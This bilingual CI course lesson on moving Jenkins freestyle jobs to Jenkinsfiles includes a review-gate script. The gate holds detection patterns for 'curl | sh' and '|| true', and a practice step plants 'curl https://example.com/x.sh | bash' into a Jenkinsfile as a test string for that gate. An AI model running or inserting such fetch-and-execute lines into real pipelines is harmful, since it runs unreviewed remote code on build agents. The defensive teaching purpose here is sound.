<p>A Jenkinsfile looks tidier with several <code>sh</code> steps. But each step is a new shell process. <code>cd</code> and <code>export</code> do not survive into the next one. <code>04-tach-buoc.sh</code> proves it with two real <code>sh</code> processes (in the output, <code>o dau</code> means "where am I" and <code>&lt;mat&gt;</code> means "lost"):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Every Pipeline sh step is a new shell process. Tried with a real shell.
set -euo pipefail
cd "$(dirname "$0")"
rm -rf thu-buoc &amp;&amp; mkdir -p thu-buoc/web &amp;&amp; cd thu-buoc
goc="$PWD"

echo '== Một ô Execute shell (một tiến trình) =='
sh -e -c 'cd web; export APP_ENV=staging; echo "o dau: &#36;{PWD#"$1"}  APP_ENV=$APP_ENV"' _ "$goc"

echo '== Tách thành hai bước sh (hai tiến trình) =='
sh -e -c 'cd web; export APP_ENV=staging'
sh -e -c 'echo "o dau: &#36;{PWD#"$1"}  APP_ENV=&#36;{APP_ENV:-&lt;mat&gt;}"' _ "$goc"</code></pre>
<div class="out">== Một ô Execute shell (một tiến trình) ==
o dau: /web  APP_ENV=staging
== Tách thành hai bước sh (hai tiến trình) ==
o dau:   APP_ENV=&lt;mat&gt;</div>
<p>To keep the behaviour, the simplest way is to leave everything in one <code>sh '''…'''</code> block. If you do split it, use Pipeline's own tools, and mind <em>where each one goes</em>:</p>
<ul>
<li><code>dir('web') { … }</code> is a <strong>step</strong> and lives inside <code>steps</code>; it replaces <code>cd</code>.</li>
<li><code>environment { … }</code> is a <strong>declarative block</strong> placed at <code>pipeline</code> or <code>stage</code> level. Writing it inside <code>steps</code> is a syntax error.</li>
<li>For a variable needed by only a few steps, inside <code>steps</code>, use <code>withEnv</code>.</li>
</ul>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment { APP_ENV = 'staging' }          // pipeline (or stage) level: replaces export
  stages { stage('Build') { steps {
    dir('web') { sh 'npm test' }               // a step inside steps: replaces cd web
    withEnv(['DEBUG=1']) { sh './ci/smoke.sh' }  // variable lives only inside this block
  } } }
}</code></pre>
<p>More on <code>environment</code> in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">lesson 2.2</a>.</p>
<p>Before running the new Jenkinsfile, let Jenkins itself check the syntax with its linter. You need your own API token (an access code used instead of a password) in an environment variable:</p>
<pre><code class="language-bash">curl -sS -X POST --user "$JENKINS_USER:$JENKINS_TOKEN" &#92;
  -F "jenkinsfile=&lt;Jenkinsfile.nhap" &#92;
  http://localhost:8080/pipeline-model-converter/validate</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> Jenkins replies either that the Jenkinsfile is valid, or with a list of errors and line numbers. The linter only checks declarative syntax; it does not know whether credentials, labels or downstream jobs exist. <strong>Done when:</strong> no syntax errors remain.</p></div>
<p>Two UI tools also spare you from memorising syntax: the <strong>Snippet Generator</strong> (<code>/pipeline-syntax</code>, fill a form to get one step) and the <strong>Declarative Directive Generator</strong> (<code>/directive-generator</code>, fill a form to get one block).</p>

<h3>What if…?</h3>
<ul>
<li><strong>The customer forbids touching old jobs?</strong> You can still ask for two low-risk things: back up <code>config.xml</code> and enable configuration history. Then build the new job beside the old one.</li>
<li><strong>The Jenkinsfile has a syntax error on one branch?</strong> That branch's build fails; other branches keep using their own files.</li>
<li><strong>A branch is renamed?</strong> For multibranch that is a new branch plus an orphaned job: build numbers restart, and old history stays on the old job until cleaned.</li>
<li><strong>You want to try a change without committing?</strong> Pipeline has <strong>Replay</strong> (run again with temporarily edited code). See <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-4-thong-bao-giao-dien">lesson 5.4</a>. Remember to put the working fix into Git.</li>
<li><strong>It is a one-off chore?</strong> Freestyle can still do it. Once it touches production or lives longer than a week, put it in Git.</li>
</ul>

<h3>cuongthai.com: does it need a Jenkinsfile?</h3>
<p>Not yet. cuongthai.com runs one VPS with Docker Compose; GitHub Actions does lint and typecheck, and deployment is the <code>deploy-nha.sh</code> script run by hand. The main idea already applies, though: <em>deploy logic is a written script, not the memory of whoever clicks</em>. On 23 September 2026 the script pushed <code>HEAD</code> as it was at push time instead of the deployed commit, leaking 26 undeployed commits to GitHub; the fix was to pin the commit SHA at the very start. The fix was that clear because the fault sat in readable text. A full Jenkins or GitLab pipeline becomes worth it when several people release, approvals are needed and you need a record of who deployed what.</p>

<h3>How companies do it</h3>
<ul>
<li>The <code>Jenkinsfile</code> lives in the application repository, changes through merge requests and needs a named approver.</li>
<li>Repositories with many branches use Multibranch Pipelines or Organization Folders, not hand-made jobs per branch.</li>
<li>Permission to edit jobs in the UI is limited to a few people; repetitive jobs are generated from code (Job DSL, JCasC).</li>
<li>Old freestyle jobs are migrated gradually by risk, one ticket each, with a rollback plan.</li>
<li>Interns often get exactly this task: "move this test job to a Jenkinsfile". Handing it in with an old-versus-new behaviour table stands out.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>1. (intern/fresher) "How do freestyle and Pipeline differ?"</strong><br>
<em>Sample answer:</em> Freestyle is configured with UI boxes stored on the controller. Pipeline is written as code, usually a Jenkinsfile in Git, so it can be reviewed, has history, runs in parallel and can pause for approval.<br>
<em>Follow-up:</em> "Is a Pipeline job necessarily in Git?" No: a "Pipeline script" pasted in the UI still lives on the controller.<br>
<em>Common mistake:</em> saying freestyle "cannot do the work". It can; it is just hard to control.</p>
<p><strong>2. (intern/fresher) "What is a Multibranch Pipeline?"</strong><br>
<em>Sample answer:</em> A job that scans a repository and creates a child job for each branch with a Jenkinsfile; each runs its own branch's file.<br>
<em>Follow-up:</em> "You pushed a new branch and no job appeared. What do you check?" Is the Jenkinsfile at the right path, was there a rescan (webhook or periodic), the read credential, branch filters, the scan log.<br>
<em>Common mistake:</em> believing Jenkins instantly knows every new branch.</p>
<p><strong>3. (1–2 years) "Migrate 40 freestyle jobs to pipelines. How?"</strong><br>
<em>Sample answer:</em> Back up, inventory, order by risk, move commands into repository scripts (with <code>set -euxo pipefail</code>), write Jenkinsfiles, run side by side with schedules, downstream jobs, notifications and deploys switched off, switch and disable the old job. Put the common parts in a shared library (pipeline code reused by many repositories).<br>
<em>Follow-up:</em> "How do you know the new job behaves like the old one?" Compare artifacts, status and side effects; watch overlap, workspace, environment variables and triggers.<br>
<em>Common mistake:</em> promising to convert everything at once with a tool.</p>
<p><strong>4. (3+ years) "What security risk does pipeline as code bring?"</strong><br>
<em>Sample answer:</em> Whoever can edit the Jenkinsfile can run commands on the agent with the job's permissions. Folders separate teams or projects, not branches: all branch jobs of a Multibranch share the credentials of that folder and its parents. So keep production credentials on a separate deploy job in another folder, with a Jenkinsfile that branch pushers cannot edit, and restrict who can trigger it. Also isolate agents for untrusted builds, require review of CI changes, be careful with fork pull requests.<br>
<em>Follow-up:</em> "Does <code>when { branch 'main' }</code> protect the production key?" Not enough: the condition sits in the very file people can edit; permissions must live outside it.<br>
<em>Common mistake:</em> "Jenkins masks passwords in logs, so it is safe".</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>01-review.sh</code> then <code>02-cong-review.mjs</code>. Then change the <code>sed</code> line so it adds <code>curl https://example.com/x.sh | bash</code> instead of <code>|| true</code> (do not run that command, just let it sit in the file) and run both again.</li>
<li>Run <code>03-quet-nhanh.mjs</code>. Predict first: if <code>release/1.0</code> is deleted before the second scan, which line changes? Add <code>git('branch', '-qD', 'release/1.0')</code> to check.</li>
<li>Run <code>05-nhap-jenkinsfile.mjs</code>. Change <code>concurrentBuild</code> in the XML to <code>true</code>, run again and explain the line that disappeared.</li>
<li>If you have the lab: create the <code>labflow-nhanh</code> job from step 3.</li>
</ol><p><strong>Done when:</strong> (1) the gate prints "tải script từ mạng rồi chạy ngay" (downloads a script and runs it at once); (2) <code>release/1.0</code> is shown as MỒ CÔI; (3) the draft no longer has <code>disableConcurrentBuilds()</code> and you can say this means two builds may overlap; (4) if attempted, you see two child jobs.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Freestyle job</span><span class="v">A job configured with UI boxes, stored on the controller.</span></div>
<div class="kv"><span class="k">Pipeline as code</span><span class="v">The pipeline definition is a file in Git that can be reviewed.</span></div>
<div class="kv"><span class="k">Jenkinsfile</span><span class="v">The repository file a Pipeline job reads to know what to do.</span></div>
<div class="kv"><span class="k">Multibranch Pipeline</span><span class="v">A job that scans a repository and creates child jobs for branches with a Jenkinsfile.</span></div>
<div class="kv"><span class="k">Indexing</span><span class="v">A pass over the branches to add or mark jobs.</span></div>
<div class="kv"><span class="k">Orphaned item</span><span class="v">A child job whose branch no longer exists.</span></div>
<div class="kv"><span class="k">Linter</span><span class="v">Checks a Jenkinsfile without running a build.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Freestyle takes effect on Save; a Jenkinsfile in Git lets people and machines see a change before it is merged.</li>
<li>A "Pipeline script" pasted in the UI is not yet pipeline as code; use "Pipeline script from SCM" or multibranch.</li>
<li>Multibranch creates a job per branch with a Jenkinsfile; something must trigger the rescan.</li>
<li>Whoever edits a Jenkinsfile can run commands, so permissions and credentials must be set outside the file.</li>
<li>Migrate freestyle one job at a time: commands into scripts with <code>set -euxo pipefail</code>, run side by side with side effects off, compare, disable rather than delete.</li>
<li>Watch the silent differences: overlapping runs, and every <code>sh</code> being a new process.</li>
</ul>
<p>Next: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-5-lab">1.5 — Chapter 1 lab and project milestone 1</a>.</p>

<h3>Sources</h3>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/multibranch/" target="_blank" rel="noopener">
  <span class="lc-ico">🌿</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Branches and Pull Requests</span><span class="lc-sub">Multibranch, indexing, BRANCH_NAME and CHANGE_ID.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline</span><span class="lc-sub">Why Pipeline, and what a Jenkinsfile in source control gives you.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/getting-started/" target="_blank" rel="noopener">
  <span class="lc-ico">🚀</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Getting started with Pipeline</span><span class="lc-sub">Pipeline script from SCM, Script Path, the two generators.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/development/" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Development Tools</span><span class="lc-sub">The declarative linter and Replay.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">checkout scm and the credential warnings.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/branch-api-plugin/blob/master/docs/user.adoc" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">Branch API plugin — user guide</span><span class="lc-sub">The Orphaned Item Strategy and periodic scanning.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/jobConfigHistory/" target="_blank" rel="noopener">
  <span class="lc-ico">🕘</span>
  <span class="lc-body"><span class="lc-title">Job Configuration History</span><span class="lc-sub">What it records for UI-configured jobs.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/declarative-pipeline-migration-assistant/" target="_blank" rel="noopener">
  <span class="lc-ico">🔄</span>
  <span class="lc-body"><span class="lc-title">Declarative Pipeline Migration Assistant</span><span class="lc-sub">What the converter does and its limits.</span></span>
</a>
<a class="link-card" href="https://blog.pypi.org/posts/2024-12-11-ultralytics-attack-analysis/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">PyPI — Ultralytics attack analysis</span><span class="lc-sub">The official account of the 2024 incident.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 1 · Bài 1.4 · Freestyle và Pipeline</span>
<h2>Freestyle sống trong giao diện của controller; Jenkinsfile sống trong Git và được review như mã</h2>
<p class="lead">Bài này trả lời: vì sao đội nghiêm túc không muốn cấu hình build bằng cách bấm, đưa Jenkinsfile vào repo thế nào, Multibranch Pipeline tự đẻ job theo nhánh ra sao, và nhận một hệ thống toàn freestyle thì bắt đầu từ đâu.</p>

<p>Tình huống tuần đầu thực tập: mentor bảo "job <code>labflow-deploy-staging</code> chạy từ lâu rồi, em chuyển nó sang Jenkinsfile giúp anh/chị, <em>đừng làm đổi hành vi</em>". Câu cuối mới là phần khó. Bài này chỉ bạn cách làm.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-0-3-doc-mot-workflow">GitHub Actions 0.3 — Đọc một workflow thật</a> và <a href="/courses/git/learn?lessonSlug=git-6-2-review">Git 6.2 — Review</a>: workflow là một tệp trong repo, và thay đổi trong repo đi qua pull request (yêu cầu gộp mã) để người khác xem trước. GitHub Actions không cho bạn lựa chọn nào khác. Jenkins thì <em>có</em>: cho bấm giao diện, và nhiều hệ thống cũ chọn cách đó.</p></div>

<p>Bài <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-9-bat-dau-khi-khong-co">0.9</a> đã dạy cách <em>nhận ra</em> một job là loại nào, còn bài <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a> cho thấy <code>config.xml</code> nằm ở đâu. Bài này đi tiếp: khác nhau ở hậu quả nào, và chuyển đổi thế nào.</p>

<h3>Liên tưởng: dặn miệng và lịch trình in ra giấy</h3>
<p><strong>Freestyle job</strong> (job cấu hình bằng cách điền ô trên giao diện) giống dặn miệng tổng đài taxi: "chiều nay đón khách ở đường này nhé". Nhanh, ai cũng làm được. Nhưng người trực ca sau không biết ai dặn, dặn lúc nào, vì sao đổi.</p>
<p><strong>Pipeline as code</strong> (pipeline viết thành mã) giống lịch trình in ra giấy: có chữ, có bản cũ để so, có người ký duyệt trước khi áp dụng. Tệp đó tên là <strong>Jenkinsfile</strong>.</p>

<h3>Ba nơi một pipeline có thể sống</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Freestyle job</span><span class="lz-v">Các ô trên giao diện, lưu thành <code>config.xml</code> trên controller (máy điều phối). Mỗi lần Save là ghi đè.</span></div>
<div class="lz-layer"><span class="lz-k">Pipeline, "Pipeline script"</span><span class="lz-v">Mã pipeline, nhưng dán vào ô trên giao diện. Có chữ "Pipeline" mà vẫn nằm trên controller.</span></div>
<div class="lz-layer"><span class="lz-k">Pipeline, "Pipeline script from SCM"</span><span class="lz-v">Jenkinsfile trong kho mã (SCM = hệ quản lý mã nguồn, ở đây là Git). Đây mới là pipeline as code đầy đủ.</span></div>
</div>
<p>Tài liệu Jenkins nêu bốn điểm Pipeline hơn cách nối nhiều job freestyle. <strong>Code</strong> (là mã, đưa được vào Git). <strong>Durable</strong> (bền: sống qua lần controller khởi động lại, kể cả ngoài ý muốn). <strong>Pausable</strong> (tạm dừng được để chờ người duyệt). <strong>Versatile</strong> (linh hoạt: rẽ nhánh song song, lặp). Ba lợi ích khi Jenkinsfile nằm trong Git: review được, có dấu vết ai đổi gì (audit trail), và chỉ có một nguồn sự thật.</p>

<h3>Vì sao bấm giao diện thì không review được</h3>
<p>Review nghĩa là người khác xem thay đổi <em>trước khi</em> nó có hiệu lực. Với freestyle, bạn bấm Save là có hiệu lực ngay ở build kế tiếp. Không có chỗ nào để người thứ hai chen vào.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Freestyle 1</span><span class="lz-t">Mở Configure, sửa ô</span><span class="lz-d">Chỉ người đang sửa nhìn thấy.</span></div>
<div class="lz-step"><span class="lz-k">Freestyle 2</span><span class="lz-t">Bấm Save</span><span class="lz-d">Có hiệu lực ngay. Nếu sai, build sau đã chạy bản sai.</span></div>
<div class="lz-step"><span class="lz-k">Git 1</span><span class="lz-t">Sửa Jenkinsfile trên nhánh</span><span class="lz-d">Nhánh chính chưa đổi gì.</span></div>
<div class="lz-step"><span class="lz-k">Git 2</span><span class="lz-t">Mở merge request</span><span class="lz-d">Người khác đọc phần khác biệt (diff), máy chạy kiểm tra.</span></div>
<div class="lz-step"><span class="lz-k">Git 3</span><span class="lz-t">Gộp vào main</span><span class="lz-d">Lúc này pipeline của main mới đổi. Cần quay lại thì revert (đảo commit).</span></div>
</div>
<p>Plugin <strong>Job Configuration History</strong> (lịch sử cấu hình job) lưu bản <code>config.xml</code> mỗi lần đổi, so được hai bản và khôi phục bản cũ của job. Nó ghi tên người đổi khi Jenkins có bật phân quyền. Rất đáng có trên hệ thống cũ. Nhưng nó cho bạn biết <em>sau khi</em> đã đổi, không chặn <em>trước</em>.</p>

<h3>Chạy thử từng bước 1: xem một thay đổi trước khi nó chạy</h3>
<p>Tạo thư mục <code>jgc-lab/b14</code>, lưu thành <code>01-review.sh</code> rồi chạy <code>bash 01-review.sh</code> (Windows: dùng Git Bash). Script tạo một kho Git tạm, rồi giả làm đồng nghiệp "chữa" CI cho kịp demo.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Một thay đổi pipeline nằm trong Git: nhìn thấy TRƯỚC khi nó chạy trên main
set -euo pipefail
cd "$(dirname "$0")"
rm -rf kho &amp;&amp; git init -q -b main kho &amp;&amp; cd kho
export GIT_AUTHOR_NAME=An GIT_AUTHOR_EMAIL=an@example.com GIT_COMMITTER_NAME=An GIT_COMMITTER_EMAIL=an@example.com
export GIT_AUTHOR_DATE='2026-12-01T09:00:00+07:00' GIT_COMMITTER_DATE='2026-12-01T09:00:00+07:00'
cat &gt; Jenkinsfile &lt;&lt;'JF'
pipeline {
  agent { label 'linux' }
  stages {
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
  }
}
JF
git add Jenkinsfile &amp;&amp; git commit -qm 'ci: them pipeline test'
git switch -qc sua-cho-kip-demo
sed 's#./ci/test.sh#./ci/test.sh || true#' Jenkinsfile &gt; moi &amp;&amp; mv moi Jenkinsfile
git commit -qam 'fix ci'
echo '== Người review thấy đúng chừng này =='
git diff main...sua-cho-kip-demo -- Jenkinsfile | tail -n +3
echo '== Nhánh main vẫn nguyên =='
git show main:Jenkinsfile | grep 'sh '
git diff main...sua-cho-kip-demo &gt; ../01-thay-doi.diff</code></pre>
<p>Output chạy thật trên máy soạn (macOS arm64):</p>
<div class="out">== Người review thấy đúng chừng này ==
--- a/Jenkinsfile
+++ b/Jenkinsfile
@@ -3,7 +3,7 @@ pipeline {
   stages {
     stage('Test') {
       steps {
-        sh './ci/test.sh'
+        sh './ci/test.sh || true'
       }
     }
   }
== Nhánh main vẫn nguyên ==
        sh './ci/test.sh'</div>
<p>Hai ký tự <code>||</code> cộng chữ <code>true</code> nghĩa là "nếu lệnh trước hỏng thì coi như thành công". Test đỏ sẽ thành xanh. Người review nhìn một dòng là thấy.</p>
<p>Vì pipeline là chữ, <em>máy</em> cũng đọc được. Lưu <code>02-cong-review.mjs</code> cạnh đó:</p>
<pre><code class="language-javascript">// Vì pipeline là CHỮ, máy đọc được nó trước khi gộp. Chạy: node 02-cong-review.mjs 01-thay-doi.diff
import fs from 'node:fs';

const rules = [
  [/&#92;|&#92;|&#92;s*true&#92;b/, 'lệnh hỏng bị nuốt (|| true)'],
  [/(curl|wget)&#92;b.*&#92;|&#92;s*(ba)?sh&#92;b/, 'tải script từ mạng rồi chạy ngay'],
  [/disable.*test|-DskipTests/i, 'tắt test'],
];

const added = fs.readFileSync(process.argv[2], 'utf8')
  .split('&#92;n')
  .filter((l) =&gt; l.startsWith('+') &amp;&amp; !l.startsWith('+++'));

let found = 0;
for (const line of added) {
  for (const [re, why] of rules) {
    if (re.test(line)) { found++; console.log(&#96;CHẶN: &#36;{why}&#92;n      &#36;{line.slice(1).trim()}&#96;); }
  }
}
console.log(&#96;dòng thêm: &#36;{added.length}, vi phạm: &#36;{found}&#96;);
process.exitCode = found ? 1 : 0;</code></pre>
<p>Chạy <code>node 02-cong-review.mjs 01-thay-doi.diff</code>, rồi <code>echo "mã thoát: $?"</code>:</p>
<div class="out">CHẶN: lệnh hỏng bị nuốt (|| true)
      sh './ci/test.sh || true'
dòng thêm: 1, vi phạm: 1
mã thoát: 1</div>
<p>Mã thoát khác 0 làm job kiểm tra đỏ. Muốn nó thật sự chặn gộp thì còn phải bật check bắt buộc trên nhánh, xem <a href="/courses/git/learn?lessonSlug=git-6-4-bao-ve-nhanh">Git 6.4 — Bảo vệ nhánh</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "có cổng tự động rồi thì khỏi review".</strong> Script trên chỉ dò ba mẫu chữ. Viết <code>|| echo bo-qua</code> là lọt. Cổng máy bắt lỗi lặp lại; người vẫn phải đọc diff. Và cổng nằm trong cùng repo thì người sửa pipeline cũng sửa được cổng, nên đặt người duyệt bắt buộc cho các tệp CI.</p></div>

<h3>Jenkinsfile trong repo: nối job với Git</h3>
<p>Ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a> bạn đã tạo job <code>labflow-test</code> kiểu này. Ba ô quyết định:</p>
<table>
<thead><tr><th>Ô trên giao diện</th><th>Ý nghĩa</th><th>Sai thì sao</th></tr></thead>
<tbody>
<tr><td>Definition = Pipeline script from SCM</td><td>Đọc pipeline từ kho mã</td><td>Chọn "Pipeline script" là Jenkinsfile trong repo bị bỏ qua</td></tr>
<tr><td>Branch Specifier = <code>*/main</code></td><td>Job này đọc nhánh nào</td><td>Bạn sửa nhánh khác, job vẫn chạy bản cũ</td></tr>
<tr><td>Script Path = <code>Jenkinsfile</code></td><td>Đường dẫn tệp trong repo (mặc định ở gốc)</td><td>Build hỏng vì không tìm thấy tệp</td></tr>
</tbody>
</table>
<p>Trong Jenkinsfile, biến đặc biệt <code>scm</code> trỏ đúng phiên bản mã đã kích hoạt lượt chạy; bước <code>checkout scm</code> kéo đúng phiên bản đó. Pipeline declarative (kiểu khai báo, có khung cố định) có agent thì tự checkout ở đầu. Cú pháp từng khối học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-1-cau-truc">bài 2.1</a>.</p>
<p>Điều hay nhất: <strong>pipeline đi cùng mã</strong>. Nhánh <code>release/1.0</code> giữ Jenkinsfile của nó. Bạn thêm bước mới ở main thì bản vá cho 1.0 không bị bắt chạy bước chưa tồn tại.</p>
<p>Điều <em>không</em> đi cùng: bản thân job (URL repo, trigger đặt trên giao diện), credential (thông tin đăng nhập), agent, plugin. Muốn đưa cả phần đó vào mã thì cần JCasC (cấu hình Jenkins bằng tệp YAML), học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-2-jcasc">bài 5.2</a>.</p>

<h3>Multibranch Pipeline: mỗi nhánh có Jenkinsfile là một job</h3>
<p>Đồ án nhóm SWP391 có năm người, mỗi người vài nhánh. Tạo tay một job cho từng nhánh thì không ai chịu nổi. <strong>Multibranch Pipeline</strong> (pipeline đa nhánh) giống một tổ trưởng đi một vòng bãi xe: xe nào có tờ lịch trình thì lập hồ sơ, xe nào rời bãi thì đánh dấu.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Khai một nguồn</span><span class="lz-d">Một job multibranch trỏ vào một repo (Branch Sources).</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Quét (indexing)</span><span class="lz-d">Jenkins duyệt các nhánh, tìm Jenkinsfile.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Tạo job con</span><span class="lz-d">Nhánh có Jenkinsfile được một job riêng, đặt biến <code>BRANCH_NAME</code>.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Quét lại</span><span class="lz-d">Thấy nhánh mới thì tạo; nhánh biến mất thì job thành orphaned (mồ côi).</span></div>
</div>
<p>Một chi tiết hay làm người mới bối rối: theo tài liệu, mặc định Jenkins <em>không tự</em> quét lại để phát hiện nhánh thêm hoặc xoá (trừ khi dùng Organization Folder, thư mục quét cả một tổ chức Git). Cần webhook (lời Git gọi báo sự kiện), hoặc bật <strong>Periodically if not otherwise run</strong> (quét định kỳ nếu không có gì gọi). Job mồ côi được xử theo <strong>Orphaned Item Strategy</strong> (luật giữ/xoá job mồ côi), và luật này chỉ áp dụng khi quét toàn bộ.</p>

<h3>Chạy thử từng bước 2: xem một lần quét làm gì</h3>
<p><code>03-quet-nhanh.mjs</code> tạo một kho Git <em>thật</em> với bốn nhánh, rồi <em>mô phỏng</em> việc quét. Mô phỏng giữ ba quy tắc: nhánh có Jenkinsfile thì thành job; mỗi job đọc Jenkinsfile của chính nhánh đó; nhánh mất thì job mồ côi. Nó bỏ qua pull request, webhook, thời hạn giữ job, và chỉ dò tên stage (chặng) bằng mẫu chữ chứ không hiểu Groovy.</p>
<pre><code class="language-javascript">// MÔ PHỎNG việc Multibranch quét nhánh. Kho Git là THẬT (tạo tạm), Jenkins thì không.
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import { fileURLToPath } from 'node:url';

const dir = fileURLToPath(new URL('kho-nhanh', import.meta.url));
const git = (...a) =&gt; execFileSync('git', ['-C', dir, ...a], { encoding: 'utf8' }).trim();

const jenkinsfile = (stages) =&gt; &#96;pipeline {&#92;n  agent { label 'linux' }&#92;n  stages {&#92;n&#36;{stages
  .map((s) =&gt; &#96;    stage('&#36;{s}') { steps { sh 'true' } }&#96;).join('&#92;n')}&#92;n  }&#92;n}&#92;n&#96;;
const commit = (file, content, msg) =&gt; {
  fs.writeFileSync(&#96;&#36;{dir}/&#36;{file}&#96;, content);
  git('add', '-A');
  git('-c', 'user.name=An', '-c', 'user.email=an@example.com', 'commit', '-qm', msg);
};

// dựng kho: main, release/1.0, feature/dat-phong, docs/huong-dan (chưa có Jenkinsfile)
fs.rmSync(dir, { recursive: true, force: true });
execFileSync('git', ['init', '-q', '-b', 'main', dir]);
commit('README.md', 'LabFlow&#92;n', 'init');
git('branch', 'docs/huong-dan');
commit('Jenkinsfile', jenkinsfile(['Test']), 'ci: test');
git('branch', 'release/1.0');
commit('Jenkinsfile', jenkinsfile(['Test', 'Smoke', 'Deploy']), 'ci: smoke, deploy');
git('switch', '-qc', 'feature/dat-phong');
commit('Jenkinsfile', jenkinsfile(['Test', 'Lint', 'Smoke', 'Deploy']), 'ci: thu them lint');
git('switch', '-q', 'main');

const jobs = new Set();
function scan(title) {
  console.log(&#96;--- &#36;{title} ---&#96;);
  const branches = git('for-each-ref', '--format=%(refname:short)', 'refs/heads').split('&#92;n');
  const found = new Set();
  for (const b of branches) {
    let text;
    try { text = execFileSync('git', ['-C', dir, 'show', &#96;&#36;{b}:Jenkinsfile&#96;], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }); }
    catch { console.log(&#96;  bỏ qua   &#36;{b} (không có Jenkinsfile)&#96;); continue; }
    found.add(b);
    const stages = [...text.matchAll(/stage&#92;('([^']+)'&#92;)/g)].map((m) =&gt; m[1]);
    // giả định Deploy được bọc when { branch 'main' }
    const run = stages.filter((s) =&gt; s !== 'Deploy' || b === 'main');
    console.log(&#96;  &#36;{jobs.has(b) ? 'giữ     ' : 'TẠO JOB '} &#36;{b}: BRANCH_NAME=&#36;{b} -&gt; &#36;{run.join(', ')}&#96;);
    jobs.add(b);
  }
  for (const b of [...jobs]) {
    if (!found.has(b)) { console.log(&#96;  MỒ CÔI   &#36;{b} (Orphaned Item Strategy quyết giữ hay xoá)&#96;); jobs.delete(b); }
  }
}

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/multibranch/');
scan('lần quét 1');
git('branch', '-qD', 'feature/dat-phong');
git('switch', '-q', 'docs/huong-dan');
commit('Jenkinsfile', jenkinsfile(['Test']), 'ci: them cho nhanh docs');
git('switch', '-q', 'main');
scan('lần quét 2: xoá nhánh feature, thêm Jenkinsfile cho nhánh docs');</code></pre>
<p>Chạy <code>node 03-quet-nhanh.mjs</code> (cần Git và Node 22 trở lên):</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/multibranch/
--- lần quét 1 ---
  bỏ qua   docs/huong-dan (không có Jenkinsfile)
  TẠO JOB  feature/dat-phong: BRANCH_NAME=feature/dat-phong -&gt; Test, Lint, Smoke
  TẠO JOB  main: BRANCH_NAME=main -&gt; Test, Smoke, Deploy
  TẠO JOB  release/1.0: BRANCH_NAME=release/1.0 -&gt; Test
--- lần quét 2: xoá nhánh feature, thêm Jenkinsfile cho nhánh docs ---
  TẠO JOB  docs/huong-dan: BRANCH_NAME=docs/huong-dan -&gt; Test
  giữ      main: BRANCH_NAME=main -&gt; Test, Smoke, Deploy
  giữ      release/1.0: BRANCH_NAME=release/1.0 -&gt; Test
  MỒ CÔI   feature/dat-phong (Orphaned Item Strategy quyết giữ hay xoá)</div>
